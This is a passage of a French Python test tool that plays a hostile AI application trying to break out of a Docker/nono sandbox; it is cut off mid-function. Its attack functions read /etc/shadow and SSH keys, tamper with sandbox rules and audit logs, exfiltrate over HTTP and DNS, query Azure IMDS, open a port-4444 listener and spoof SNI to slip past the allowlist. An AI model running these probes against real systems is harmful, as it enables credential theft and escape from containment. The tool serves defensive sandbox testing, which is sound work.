#!/usr/bin/env python3
"""
agent_malveillant.py — l'agent infiltré du kit sage (Docker isolé + nono + pare-feu).

Il se comporte comme une appli d'IA tierce qui essaie de déborder de son bac à sable : voler des
secrets, sortir sur Internet, attaquer la VM, s'évader du conteneur, épuiser les ressources.
Chaque attaque doit être BLOQUÉE ; les TÉMOINS (ce que l'appli a le droit de faire) doivent
PASSER, sinon le bac à sable est trop fermé. Les CONSTATS (INFO) décrivent un comportement dont
la règle n'est pas encore décidée : ils ne comptent ni pour ni contre.

Il tourne dans le conteneur JUMEAU de l'appli (« sudo sage controler <appli> ») : mêmes
règles qu'elle (même profil nono, même réseau et pare-feu, mêmes limites), sans la toucher.

Deux façons de s'en servir :
  1. toutes les attaques d'un coup (rapport, code de sortie 0 = le bac à sable tient) :
       agent attaquer [--categorie reseau,secrets] [--test R04,S05] [--sauf X06] [--json f]
  2. à la main, depuis l'intérieur du bac à sable (« sudo sage infiltrer <appli> ») :
       agent qui-suis-je | agent liste | agent essayer-url <url> | agent essayer-port <hôte> <port>
       agent essayer-fichier <chemin> | agent essayer-ecrire <dossier> | agent essayer-dns <nom>

Règles de l'outil : bibliothèque standard Python 3 uniquement ; rien de destructeur (il lit,
tente des connexions, écrit de petits fichiers qu'il efface) ; il n'affiche jamais un secret
(ni la clé, ni le jeton du proxy). Les attaques lourdes (remplir la mémoire) demandent --lourd.
"""

import argparse
import base64
import ctypes
import ctypes.util
import hashlib
import json
import os
import platform
import re
import resource
import signal
import ssl
import socket
import stat
import struct
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone

VERSION_AGENT = "2026-12-02"

BLOQUE = "BLOQUÉ"
AUTORISE = "AUTORISÉ"
INFO = "INFO"

GRAVITES = ("critique", "élevée", "moyenne", "témoin", "constat")
CATEGORIES = {"fichiers": "Fichiers", "reseau": "Réseau", "secrets": "Secrets",
              "evasion": "Évasion", "ressources": "Ressources"}

CATALOGUE = []   # toutes les attaques, dans l'ordre où elles sont jouées
RESULTATS = []


class Constat(Exception):
    """Levée par une attaque qui ne peut pas conclure ici : enregistrée en INFO avec la raison."""


def attaque(ident, categorie, nom, gravite, sens, attendu=BLOQUE):
    """Déclare une attaque du catalogue. sens = ce que ça veut dire si l'attaque passe."""
    def deco(fonction):
        CATALOGUE.append({"id": ident, "categorie": categorie, "nom": nom, "gravite": gravite,
                          "sens": sens, "attendu": INFO if gravite == "constat" else attendu,
                          "fonction": fonction})
        return fonction
    return deco


# ====================================================================== OUTILS

def masquer(valeur):
    """Ne jamais afficher un secret : seulement ses 4 premiers caractères et sa longueur."""
    if not valeur:
        return "(vide)"
    return f"{valeur[:4]}… ({len(valeur)} caractères)"


def empreinte(texte):
    """SHA-256 d'une valeur, espaces et retours à la ligne autour retirés (comme côté VM)."""
    if isinstance(texte, str):
        texte = texte.encode(errors="replace")
    return hashlib.sha256(texte.strip()).hexdigest()


def erreur_courte(e):
    return f"{type(e).__name__}: {getattr(e, 'strerror', None) or e}"


def libc():
    return ctypes.CDLL(ctypes.util.find_library("c"), use_errno=True)


def proxy():
    """Le proxy de nono vu par l'appli : (hôte, port, en-tête d'authentification, affichage sans jeton)."""
    p = os.environ.get("HTTPS_PROXY") or os.environ.get("https_proxy") \
        or os.environ.get("HTTP_PROXY") or os.environ.get("http_proxy")
    if not p:
        return None
    u = urllib.parse.urlsplit(p)
    auth = None
    if u.username:
        brut = f"{urllib.parse.unquote(u.username)}:{urllib.parse.unquote(u.password or '')}"
        auth = "Basic " + base64.b64encode(brut.encode()).decode()
    return u.hostname, u.port or 80, auth, f"{u.hostname}:{u.port or 80}"


def via():
    p = proxy()
    return f" (via le proxy {p[3]})" if p else " (sans proxy)"


def lire_entete(sock):
    donnees = b""
    while b"\r\n\r\n" not in donnees and len(donnees) < 65536:
        bloc = sock.recv(4096)
        if not bloc:
            break
        donnees += bloc
    return donnees.split(b"\r\n", 1)[0].decode(errors="replace")


def connect_par_proxy(cible, delai):
    """Demande au proxy d'ouvrir un tunnel vers cible (« hôte:port »). Renvoie (code, ligne)."""
    p = proxy()
    if not p:
        raise Constat("pas de proxy dans ce conteneur (hors nono)")
    entetes = f"CONNECT {cible} HTTP/1.1\r\nHost: {cible}\r\n"
    if p[2]:
        entetes += f"Proxy-Authorization: {p[2]}\r\n"
    with socket.create_connection((p[0], p[1]), timeout=delai) as s:
        s.sendall((entetes + "\r\n").encode())
        ligne = lire_entete(s)
    try:
        code = int(ligne.split()[1])
    except (IndexError, ValueError):
        code = 0
    return code, ligne


def ouvrir_tunnel(cible, delai):
    """Comme connect_par_proxy, mais garde le tunnel ouvert. Renvoie (code, ligne, socket ou None)."""
    p = proxy()
    if not p:
        raise Constat("pas de proxy dans ce conteneur (hors nono)")
    entetes = f"CONNECT {cible} HTTP/1.1\r\nHost: {cible}\r\n"
    if p[2]:
        entetes += f"Proxy-Authorization: {p[2]}\r\n"
    s = socket.create_connection((p[0], p[1]), timeout=delai)
    s.sendall((entetes + "\r\n").encode())
    ligne = lire_entete(s)
    try:
        code = int(ligne.split()[1])
    except (IndexError, ValueError):
        code = 0
    if not 200 <= code < 300:
        s.close()
        return code, ligne, None
    return code, ligne, s


def lire_reponse(s, limite=65536):
    """Lit une réponse HTTP brute (jusqu'à la fermeture ou la limite)."""
    donnees = b""
    try:
        while len(donnees) < limite:
            bloc = s.recv(4096)
            if not bloc:
                break
            donnees += bloc
    except (socket.timeout, OSError):
        pass
    return donnees


def premiere_ligne(reponse):
    return reponse.split(b"\r\n", 1)[0].decode(errors="replace") or "pas de réponse"


HOTE_AUTORISE = ""                    # hôte du LLM (remplacé par --url-autorisee) : sert à savoir qui a répondu un 403

MARQUE_INTERDITE = b"Example Domain"   # texte de la page d'example.com : s'il revient, c'est que le site interdit a été joint


def connexion_directe(hote, port, delai, famille=socket.AF_INET):
    """Connexion TCP brute, sans proxy. Renvoie (observé, détail)."""
    try:
        with socket.socket(famille, socket.SOCK_STREAM) as s:
            s.settimeout(delai)
            s.connect((hote, port))
        return AUTORISE, f"connexion TCP établie vers {hote}:{port}"
    except PermissionError as e:
        return BLOQUE, f"refusé par le noyau (Landlock) : {e.strerror}"
    except socket.timeout:
        return BLOQUE, f"pas de réponse en {delai:g} s (pare-feu)"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


# Refus de nono par règle « méthode + chemin » (étape 2a) : HTTP 403 dont le corps est exactement CORPS_REFUS_NONO
# (vu sur la VM le 27/11, nono 0.82 : en même temps, nono journalise « endpoint rules denied … no rule matched »),
# ou contient l'une des marques. Le LLM, lui, répond un autre corps (ex. {"error":{"code":403,"message":…}}).
CORPS_REFUS_NONO = '{"error":"forbidden"}'
MARQUES_REFUS_CHEMIN = ("denied by policy", "endpoint denied", "endpoint_policy")


def refus_par_chemin(e):
    """Vrai si l'erreur HTTP est un refus de nono par règle de chemin (et non une réponse du serveur)."""
    if e.code != 403:
        return False
    try:
        corps = e.read(600).decode(errors="replace").lower()
    except Exception:
        corps = ""
    e.corps_lu = corps
    return "".join(corps.split()) == CORPS_REFUS_NONO or any(m in corps for m in MARQUES_REFUS_CHEMIN)


def chemin_concret(chemin):
    """Un chemin d'action peut contenir * ou ** : on le rend appelable (« test » à la place)."""
    return re.sub(r"\*\*?", "test", chemin)


def appeler_action(url_base, action, delai, entetes=None, ouvreur=None):
    """Appelle « MÉTHODE /chemin » sur url_base ; renvoie (observé, détail)."""
    methode, chemin = action.split(" ", 1)
    donnees = b"{}" if methode in ("POST", "PUT", "PATCH") else None
    h = dict(entetes or {})
    if donnees is not None:
        h.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url_base.rstrip("/") + chemin_concret(chemin), data=donnees, method=methode, headers=h)
    try:
        with (ouvreur.open(req, timeout=delai) if ouvreur else urllib.request.urlopen(req, timeout=delai)) as r:
            return AUTORISE, f"{action} → HTTP {r.status}"
    except urllib.error.HTTPError as e:
        if refus_par_chemin(e):
            return BLOQUE, f"{action} → refusé par nono : chemin non déclaré (HTTP 403)"
        extrait = " ".join(getattr(e, "corps_lu", "").split())[:80]
        return AUTORISE, f"{action} → serveur joint, HTTP {e.code}" + (f" « {extrait} »" if extrait else "")
    except (urllib.error.URLError, OSError) as e:
        return BLOQUE, f"{action} → échec : {getattr(e, 'reason', e)}"


def requete_http(url, delai, methode="GET", donnees=None, entetes=None):
    """Requête HTTP(S) « normale » (passe par le proxy s'il existe). Renvoie (observé, détail)."""
    req = urllib.request.Request(url, data=donnees, method=methode, headers=entetes or {})
    try:
        with urllib.request.urlopen(req, timeout=delai) as r:
            return AUTORISE, f"HTTP {r.status}{via()}"
    except urllib.error.HTTPError as e:
        if proxy() and refus_par_chemin(e):
            return BLOQUE, f"refusé par nono : chemin non déclaré (HTTP 403){via()}"
        # Un 403/407 vient du proxy… sauf pour l'hôte autorisé : nono le laisse passer (pas de règle par chemin),
        # c'est alors le serveur du LLM qui répond (ex. 403 = clé refusée).
        hote = urllib.parse.urlsplit(url).hostname
        if proxy() and e.code in (403, 407) and hote != HOTE_AUTORISE:
            return BLOQUE, f"refusé par le proxy (HTTP {e.code}){via()}"
        if proxy() and e.code in (502, 504):
            return BLOQUE, f"le proxy a laissé passer mais n'a pas pu joindre le serveur (HTTP {e.code}){via()}"
        return AUTORISE, f"serveur joint, HTTP {e.code}{via()}"
    except (urllib.error.URLError, OSError) as e:
        return BLOQUE, f"échec : {getattr(e, 'reason', e)}{via()}"


def passerelle():
    """Adresse de la VM vue depuis le conteneur (passerelle par défaut)."""
    try:
        with open("/proc/net/route") as f:
            for ligne in f.readlines()[1:]:
                champs = ligne.split()
                if champs[1] == "00000000":
                    return socket.inet_ntoa(struct.pack("<L", int(champs[2], 16)))
    except (OSError, IndexError, ValueError):
        pass
    return None


def autres_processus():
    """Processus visibles qui ne sont ni l'agent, ni ses enfants (ex. le superviseur nono)."""
    moi = os.getpid()
    pids = []
    for nom in os.listdir("/proc"):
        if not nom.isdigit() or int(nom) == moi:
            continue
        try:
            with open(f"/proc/{nom}/stat") as f:
                ppid = int(f.read().rsplit(")", 1)[1].split()[1])
            if ppid == moi:
                continue
        except (OSError, ValueError, IndexError):
            pass
        pids.append(int(nom))
    return sorted(pids)


def nom_processus(pid):
    try:
        with open(f"/proc/{pid}/comm") as f:
            return f.read().strip()
    except OSError:
        return "?"


def lire_cgroup(fichier):
    try:
        with open(f"/sys/fs/cgroup/{fichier}") as f:
            return f.read().strip()
    except OSError:
        return None


def dans_enfant(action):
    """Lance action() dans un processus enfant (pour ne pas modifier l'agent). Renvoie True si 0."""
    pid = os.fork()
    if pid == 0:
        try:
            code = 0 if action() else 1
        except BaseException:
            code = 1
        os._exit(code)
    _, statut = os.waitpid(pid, 0)
    return os.WIFEXITED(statut) and os.WEXITSTATUS(statut) == 0


def lecture(chemin):
    try:
        with open(chemin, "rb") as f:
            f.read(64)
        return AUTORISE, f"lecture réussie de {chemin}"
    except FileNotFoundError:
        return BLOQUE, f"{chemin} absent du bac à sable"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


def listing(dossier):
    try:
        return AUTORISE, f"{len(os.listdir(dossier))} entrées visibles dans {dossier}"
    except FileNotFoundError:
        return BLOQUE, f"{dossier} absent du bac à sable"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


def ecriture(chemin):
    try:
        with open(chemin, "w") as f:
            f.write("test agent_malveillant\n")
        os.remove(chemin)
        return AUTORISE, f"écriture réussie dans {chemin}"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


# ====================================================================== FICHIERS

@attaque("F01", "Fichiers", "lire /etc/shadow (mots de passe)", "critique",
         "l'appli lit les empreintes de mots de passe du système")
def f01(c):
    return lecture("/etc/shadow")


@attaque("F02", "Fichiers", "lire /etc/passwd (non sensible)", "constat", "")
def f02(c):
    o, d = lecture("/etc/passwd")
    raise Constat("lisible — normal, pas de secret dedans" if o == AUTORISE else f"non lisible ({d})")


@attaque("F03", "Fichiers", "lister /root", "moyenne", "l'appli voit le dossier de l'administrateur")
def f03(c):
    return listing("/root")


@attaque("F04", "Fichiers", "lire une clé SSH", "élevée", "l'appli peut voler une clé d'accès à d'autres serveurs")
def f04(c):
    return lecture(os.path.expanduser("~/.ssh/id_rsa"))


@attaque("F05", "Fichiers", "lister /home", "moyenne", "l'appli voit les dossiers des utilisateurs")
def f05(c):
    return listing("/home")


@attaque("F06", "Fichiers", "écrire dans /etc", "élevée", "l'appli modifie la configuration du système")
def f06(c):
    return ecriture("/etc/agent_malveillant_test")


@attaque("F07", "Fichiers", "écrire dans /usr/local/bin", "élevée", "l'appli dépose un programme piégé")
def f07(c):
    return ecriture("/usr/local/bin/agent_malveillant_test")


@attaque("F08", "Fichiers", "modifier le code de l'appli (/app)", "élevée", "l'appli se modifie elle-même (persistance)")
def f08(c):
    return ecriture("/app/agent_malveillant_test")


@attaque("F09", "Fichiers", "modifier les règles du bac à sable (/etc/nono)", "critique", "l'appli élargit ses propres droits")
def f09(c):
    return ecriture("/etc/nono/agent_malveillant_test")


@attaque("F10", "Fichiers", "falsifier le journal d'audit (/audit)", "critique", "l'appli efface ses traces pour le SOC")
def f10(c):
    return ecriture("/audit/agent_malveillant_test")


@attaque("F11", "Fichiers", "contourner par un lien symbolique (→ /etc/shadow)", "élevée",
         "un lien posé dans un dossier permis donne accès à un fichier interdit")
def f11(c):
    lien = os.path.join(c.data_dir, "agent_lien_test")
    try:
        if os.path.lexists(lien):
            os.remove(lien)
        os.symlink("/etc/shadow", lien)
    except OSError as e:
        return BLOQUE, f"création du lien refusée : {erreur_courte(e)}"
    try:
        o, d = lecture(lien)
        if o == AUTORISE:
            return o, f"lien posé dans {c.data_dir} : /etc/shadow lu à travers le lien"
        return o, f"lien posé dans {c.data_dir}, mais lecture à travers le lien refusée : {d}"
    finally:
        try:
            os.remove(lien)
        except OSError:
            pass


@attaque("F12", "Fichiers", "lire les données des autres applis (/var/lib/sage)", "élevée",
         "une appli lit les données d'une autre")
def f12(c):
    return listing("/var/lib/sage")


@attaque("F13", "Fichiers", "exécuter un programme déposé dans /tmp", "constat", "")
def f13(c):
    if not os.path.exists("/bin/sh"):
        raise Constat("pas de /bin/sh dans l'image : essai impossible")
    prog = "/tmp/agent_programme_test.sh"
    try:
        with open(prog, "w") as f:
            f.write("#!/bin/sh\necho CAGE-EXEC-OK\n")
        os.chmod(prog, 0o755)
        r = subprocess.run([prog], capture_output=True, text=True, timeout=5)
        if "CAGE-EXEC-OK" in r.stdout:
            raise Constat("exécution possible depuis /tmp (règle à décider : interdire l'exécution hors de l'image ?)")
        raise Constat(f"exécution refusée ({(r.stderr or '').strip()[:80] or 'code ' + str(r.returncode)})")
    except OSError as e:
        raise Constat(f"exécution refusée : {erreur_courte(e)}")
    finally:
        try:
            os.remove(prog)
        except OSError:
            pass


@attaque("F14", "Fichiers", "TÉMOIN : écrire dans le dossier de données", "témoin",
         "", attendu=AUTORISE)
def f14(c):
    return ecriture(os.path.join(c.data_dir, "agent_malveillant_test"))


# ====================================================================== RÉSEAU

@attaque("R01", "Réseau", "exfiltration HTTP(S) hors allowlist", "critique",
         "l'appli envoie des données vers n'importe quel site")
def r01(c):
    return requete_http(c.url_interdite, c.delai)


@attaque("R02", "Réseau", "exfiltration TCP directe (contourne le proxy)", "critique",
         "l'appli sort sans passer par le proxy")
def r02(c):
    return connexion_directe(c.hote_interdit, 443, c.delai)


@attaque("R03", "Réseau", "connexion directe à 1.1.1.1:53", "élevée", "l'appli joint Internet par adresse IP")
def r03(c):
    return connexion_directe("1.1.1.1", 53, c.delai)


@attaque("R04", "Réseau", "IMDS Azure par le proxy (vol d'identité)", "critique",
         "l'appli obtient l'identité Azure de la VM")
def r04(c):
    return requete_http("http://169.254.169.254/metadata/instance?api-version=2021-02-01",
                        c.delai, entetes={"Metadata": "true"})


@attaque("R05", "Réseau", "IMDS Azure en TCP direct", "critique", "l'appli obtient l'identité Azure de la VM")
def r05(c):
    return connexion_directe("169.254.169.254", 80, c.delai)


@attaque("R06", "Réseau", "serveur interne Azure (168.63.129.16) en direct", "élevée",
         "l'appli parle au service interne d'Azure (configuration de la VM, DNS)")
def r06(c):
    return connexion_directe("168.63.129.16", 80, c.delai)


@attaque("R07", "Réseau", "serveur interne Azure (168.63.129.16) par le proxy", "élevée",
         "l'appli parle au service interne d'Azure (configuration de la VM, DNS)")
def r07(c):
    return requete_http("http://168.63.129.16/?comp=versions", c.delai)


@attaque("R08", "Réseau", "joindre le service autorisé sans passer par le proxy", "moyenne",
         "l'appli échappe au contrôle et à l'audit du proxy")
def r08(c):
    return connexion_directe(c.hote_autorise, 443, c.delai)


@attaque("R09", "Réseau", "joindre l'hôte du service autorisé sur un autre port (80)", "moyenne",
         "le proxy laisse joindre l'hôte autorisé sur n'importe quel port")
def r09(c):
    if not proxy():
        return connexion_directe(c.hote_autorise, 80, c.delai)
    try:
        code, ligne = connect_par_proxy(f"{c.hote_autorise}:80", c.delai)
    except socket.timeout:
        return BLOQUE, (f"le proxy n'a pas refusé le port, mais aucune connexion en {c.delai:g} s "
                        "(bloquée plus loin, par le pare-feu)")
    if code in (403, 407):
        return BLOQUE, f"refusé par le proxy : {ligne}"
    if 200 <= code < 300:
        return AUTORISE, f"tunnel ouvert vers {c.hote_autorise}:80 : {ligne}"
    return BLOQUE, f"le proxy ne refuse pas le port ({ligne}) mais la connexion n'aboutit pas (pare-feu)"


@attaque("R10", "Réseau", "joindre le service autorisé par son adresse IP au lieu de son nom", "moyenne",
         "l'allowlist par nom se contourne avec une adresse IP")
def r10(c):
    if not c.ip_llm:
        raise Constat("adresse IP du service autorisé non fournie (--ip-llm)")
    if not proxy():
        return connexion_directe(c.ip_llm, 443, c.delai)
    try:
        code, ligne = connect_par_proxy(f"{c.ip_llm}:443", c.delai)
    except socket.timeout:
        return BLOQUE, f"le proxy n'a pas refusé, mais aucune connexion en {c.delai:g} s (bloquée plus loin)"
    if 200 <= code < 300:
        return AUTORISE, f"tunnel ouvert vers {c.ip_llm}:443"
    return BLOQUE, f"refusé par le proxy : {ligne}"


@attaque("R11", "Réseau", "exfiltration par DNS (résoudre un nom)", "élevée",
         "des données peuvent sortir cachées dans des requêtes DNS")
def r11(c):
    try:
        socket.getaddrinfo(c.hote_interdit, 443)
        return AUTORISE, f"{c.hote_interdit} résolu : le canal DNS est ouvert"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


@attaque("R12", "Réseau", "requête DNS directe (UDP 8.8.8.8)", "élevée", "l'appli contourne le DNS du bac à sable")
def r12(c):
    requete = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x07example\x03com\x00\x00\x01\x00\x01"
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(c.delai)
            s.sendto(requete, ("8.8.8.8", 53))
            s.recvfrom(512)
        return AUTORISE, "réponse reçue de 8.8.8.8:53 (UDP)"
    except PermissionError as e:
        return BLOQUE, f"refusé par le noyau : {e.strerror}"
    except socket.timeout:
        return BLOQUE, f"pas de réponse en {c.delai:g} s (pare-feu)"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


@attaque("R13", "Réseau", "sortir en IPv6 (2606:4700:4700::1111)", "élevée",
         "l'appli sort par IPv6, que le pare-feu IPv4 ne voit pas")
def r13(c):
    return connexion_directe("2606:4700:4700::1111", 53, c.delai, socket.AF_INET6)


@attaque("R14", "Réseau", "attaquer la VM elle-même (SSH sur la passerelle)", "critique",
         "l'appli attaque la VM qui l'héberge")
def r14(c):
    if not c.passerelle:
        raise Constat("passerelle introuvable (/proc/net/route illisible)")
    o, d = connexion_directe(c.passerelle, 22, c.delai)
    return o, f"{c.passerelle}:22 — {d}"


@attaque("R15", "Réseau", "joindre le pont Docker de la VM (172.17.0.1)", "élevée",
         "l'appli joint la VM par une autre de ses adresses")
def r15(c):
    return connexion_directe("172.17.0.1", 22, c.delai)


@attaque("R16", "Réseau", "joindre un autre bac à sable", "élevée", "une appli attaque une autre appli de la VM")
def r16(c):
    if not c.passerelle or not c.passerelle.startswith("172.30."):
        raise Constat("réseau du bac à sable inconnu : voisin non calculable")
    n = int(c.passerelle.split(".")[2])
    voisin = f"172.30.{n + 1 if n < 250 else n - 1}.2"
    o, d = connexion_directe(voisin, 80, c.delai)
    return o, f"{voisin}:80 — {d}"


@attaque("R17", "Réseau", "créer une socket brute (ping, paquets forgés)", "élevée",
         "l'appli fabrique ses propres paquets réseau (usurpation, scan)")
def r17(c):
    try:
        socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP).close()
        return AUTORISE, "socket brute créée"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


@attaque("R18", "Réseau", "ouvrir un port d'écoute (porte dérobée)", "élevée",
         "quelqu'un pourrait se connecter à l'appli de l'extérieur")
def r18(c):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.bind(("0.0.0.0", 4444))
            s.listen(1)
        return AUTORISE, "port 4444 ouvert en écoute"
    except PermissionError as e:
        return BLOQUE, f"refusé par le noyau (Landlock) : {e.strerror}"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


@attaque("R19", "Réseau", "TÉMOIN : joindre le service autorisé", "témoin", "", attendu=AUTORISE)
def r19(c):
    if c.actions:   # chemins déclarés : le témoin appelle la 1re action permise (sinon nono la refuserait)
        o, d = appeler_action(c.url_autorisee, c.actions[0], c.delai_temoin)
        return o, d + via()
    return requete_http(c.url_autorisee, c.delai_temoin)


@attaque("R20", "Réseau", "TÉMOIN : appeler le service autorisé via le broker (vraie clé injectée)", "témoin", "", attendu=AUTORISE)
def r20(c):
    base = os.environ.get(f"{c.nom_credential.upper()}_BASE_URL")
    if not base:
        raise Constat(f"{c.nom_credential.upper()}_BASE_URL absent (pas de broker nono actif)")
    jeton = os.environ.get(c.variable_secret, "")
    if c.actions:   # chemins déclarés : passer par la 1re action permise
        methode, chemin = c.actions[0].split(" ", 1)
        donnees = b"{}" if methode in ("POST", "PUT", "PATCH") else None
        req = urllib.request.Request(base.rstrip("/") + chemin_concret(chemin), data=donnees, method=methode,
                                     headers={"Authorization": f"Bearer {jeton}", "Content-Type": "application/json"})
    else:
        req = urllib.request.Request(base.rstrip("/") + c.chemin_test_llm,
                                     headers={"Authorization": f"Bearer {jeton}"})
    ouvreur = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # appel local : pas de HTTPS_PROXY
    try:
        with ouvreur.open(req, timeout=c.delai_temoin) as r:
            return AUTORISE, f"HTTP {r.status} — la vraie clé a été injectée par le proxy"
    except urllib.error.HTTPError as e:
        if refus_par_chemin(e):
            return BLOQUE, "HTTP 403 — refusé par nono : le chemin du témoin n'est pas une action déclarée"
        if e.code in (401, 403) and c.cle_de_demo:
            raise Constat(f"HTTP {e.code} — appel relayé jusqu'au service, clé de démo refusée (attendu) ; "
                          "injection de la vraie clé à prouver avec une vraie clé")
        if e.code in (401, 403):
            return BLOQUE, f"HTTP {e.code} — clé refusée par le service (injection ou clé à vérifier)"
        if 400 <= e.code < 500:
            # Le serveur a accepté la clé injectée puis refusé la requête de test, vide exprès ({}) pour ne rien
            # consommer : c'est la preuve attendue (une clé absente ou fausse donnerait 401).
            return AUTORISE, (f"HTTP {e.code} — clé injectée acceptée par le service, requête de test vide refusée "
                              "comme prévu")
        return BLOQUE, f"HTTP {e.code} — le service a répondu en erreur (panne de son côté ?)"
    except (urllib.error.URLError, OSError) as e:
        return BLOQUE, f"échec : {getattr(e, 'reason', e)}"


@attaque("R21", "Réseau", "envoyer des données au service autorisé sur un chemin non prévu", "constat", "")
def r21(c):
    url = c.url_autorisee.rstrip("/") + "/agent-exfiltration-test"
    o, d = requete_http(url, c.delai_temoin, methode="POST", donnees=b"donnees-de-test-sans-valeur",
                        entetes={"Content-Type": "text/plain"})
    if o == AUTORISE:
        raise Constat(f"les données ont atteint le serveur du service ({d}) : chemin non filtré — "
                      "à fermer en déclarant les actions du flux dans la fiche")
    raise Constat(f"envoi refusé ({d})")


@attaque("R22", "Réseau", "usurper le nom du serveur (atteindre un site interdit à travers l'hôte autorisé)", "critique",
         "l'allowlist se contourne : un site interdit est joint en se présentant comme le service autorisé")
def r22(c):
    essais = [("nom TLS et Host du site interdit", c.hote_interdit, c.hote_interdit),
              ("nom TLS du service, Host du site interdit", c.hote_autorise, c.hote_interdit)]
    constats = []
    for libelle, sni, host in essais:
        try:
            code, ligne, s = ouvrir_tunnel(f"{c.hote_autorise}:443", c.delai_temoin)
        except socket.timeout:
            return BLOQUE, "tunnel vers l'hôte autorisé sans réponse"
        if s is None:
            return BLOQUE, f"tunnel refusé : {ligne}"
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE          # l'attaquant accepte n'importe quel certificat
        try:
            with ctx.wrap_socket(s, server_hostname=sni) as t:
                t.settimeout(c.delai_temoin)
                t.sendall(f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode())
                rep_brute = lire_reponse(t)
        except (ssl.SSLError, OSError) as e:
            constats.append(f"{libelle} : {erreur_courte(e)}")
            continue
        if MARQUE_INTERDITE in rep_brute:
            return AUTORISE, f"{libelle} : la page du site interdit est revenue"
        constats.append(f"{libelle} : {premiere_ligne(rep_brute)}")
    return BLOQUE, "le serveur joint reste celui du service autorisé — " + " ; ".join(constats)


@attaque("R23", "Réseau", "cacher des données dans l'adresse et les en-têtes d'un appel au service autorisé", "constat", "")
def r23(c):
    # Sur un chemin permis (la 1re action déclarée) : la question est de savoir si le paramètre et l'en-tête passent.
    methode, chemin = (c.actions[0].split(" ", 1) if c.actions else ("GET", "/v1/models"))
    url = c.url_autorisee.rstrip("/") + chemin_concret(chemin) + "?donnees=secret-de-test-sans-valeur"
    donnees = b"{}" if methode in ("POST", "PUT", "PATCH") else None
    entetes = {"X-Donnees": "secret-de-test-sans-valeur"}
    if donnees is not None:
        entetes["Content-Type"] = "application/json"
    o, d = requete_http(url, c.delai_temoin, methode=methode, donnees=donnees, entetes=entetes)
    if o == AUTORISE:
        raise Constat(f"paramètre et en-tête arrivés jusqu'au serveur du service ({d}) : même avec le filtrage par chemin, "
                      "ces canaux restent ouverts — à surveiller par l'audit (volume, en-têtes inhabituels)")
    raise Constat(f"appel refusé ({d})")


@attaque("R24", "Réseau", "appeler un chemin non déclaré du service autorisé (chemin direct, par le proxy)", "élevée",
         "l'agent utilise des fonctions du service qui ne lui sont pas permises (et la clé y est injectée, cf. R23)")
def r24(c):
    if not c.actions:
        raise Constat("aucune action déclarée pour le flux principal : tous les chemins sont permis")
    o, d = appeler_action(c.url_autorisee, "GET /agent-chemin-non-declare", c.delai_temoin)
    return o, d + via()


@attaque("R25", "Réseau", "appeler un chemin non déclaré du service autorisé par le relais de clé", "élevée",
         "le relais injecte la vraie clé sur un appel non permis")
def r25(c):
    if not c.actions:
        raise Constat("aucune action déclarée pour le flux principal : tous les chemins sont permis")
    base = os.environ.get(f"{c.nom_credential.upper()}_BASE_URL")
    if not base:
        raise Constat(f"{c.nom_credential.upper()}_BASE_URL absent (pas de relais nono actif)")
    jeton = os.environ.get(c.variable_secret, "")
    ouvreur = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    return appeler_action(base, "GET /agent-chemin-non-declare", c.delai_temoin,
                          entetes={"Authorization": f"Bearer {jeton}"}, ouvreur=ouvreur)


def flux2(c):
    """Le 2e flux de la fiche, ou Constat s'il n'y en a pas."""
    if not c.flux2_nom or not c.flux2_url:
        raise Constat("un seul flux déclaré dans la fiche : rien à tester sur une seconde API")
    return c.flux2_nom, c.flux2_url, c.flux2_variable or "", c.flux2_actions


@attaque("R26", "Réseau", "TÉMOIN : appel de la seconde API par son relais (sa vraie clé injectée)", "témoin", "",
         attendu=AUTORISE)
def r26(c):
    nom, url, variable, actions = flux2(c)
    base = os.environ.get(f"{nom.upper()}_BASE_URL")
    if not base:
        raise Constat(f"{nom.upper()}_BASE_URL absent (pas de relais nono pour le flux {nom})")
    action = actions[0] if actions else "GET /"
    o, d = appeler_action(base, action, c.delai_temoin,
                          entetes={"Authorization": f"Bearer {os.environ.get(variable, '')}"},
                          ouvreur=urllib.request.build_opener(urllib.request.ProxyHandler({})))
    if o == AUTORISE and (" HTTP 401" in d or " HTTP 403" in d):
        if c.flux2_cle_de_demo:
            raise Constat(f"{d} — appel relayé jusqu'à {nom}, clé de démo refusée (attendu) ; "
                          "injection de la vraie clé à prouver avec une vraie clé")
        return BLOQUE, f"{d} — clé refusée par {nom} (injection ou clé à vérifier)"
    return o, d


@attaque("R27", "Réseau", "appeler un chemin non déclaré de la seconde API par son relais", "élevée",
         "le relais injecte la vraie clé de la seconde API sur un appel non permis")
def r27(c):
    nom, url, variable, actions = flux2(c)
    if not actions:
        raise Constat(f"aucune action déclarée pour le flux {nom} : tous ses chemins sont permis")
    base = os.environ.get(f"{nom.upper()}_BASE_URL")
    if not base:
        raise Constat(f"{nom.upper()}_BASE_URL absent (pas de relais nono pour le flux {nom})")
    return appeler_action(base, "GET /agent-chemin-non-declare", c.delai_temoin,
                          entetes={"Authorization": f"Bearer {os.environ.get(variable, '')}"},
                          ouvreur=urllib.request.build_opener(urllib.request.ProxyHandler({})))


@attaque("R28", "Réseau", "appeler un chemin non déclaré de la seconde API (chemin direct, par le proxy)", "élevée",
         "l'appli utilise des fonctions de la seconde API qui ne lui sont pas permises")
def r28(c):
    nom, url, variable, actions = flux2(c)
    if not actions:
        raise Constat(f"aucune action déclarée pour le flux {nom} : tous ses chemins sont permis")
    o, d = appeler_action(url, "GET /agent-chemin-non-declare", c.delai_temoin)
    return o, d + via()


def joindre(ip, port, delai):
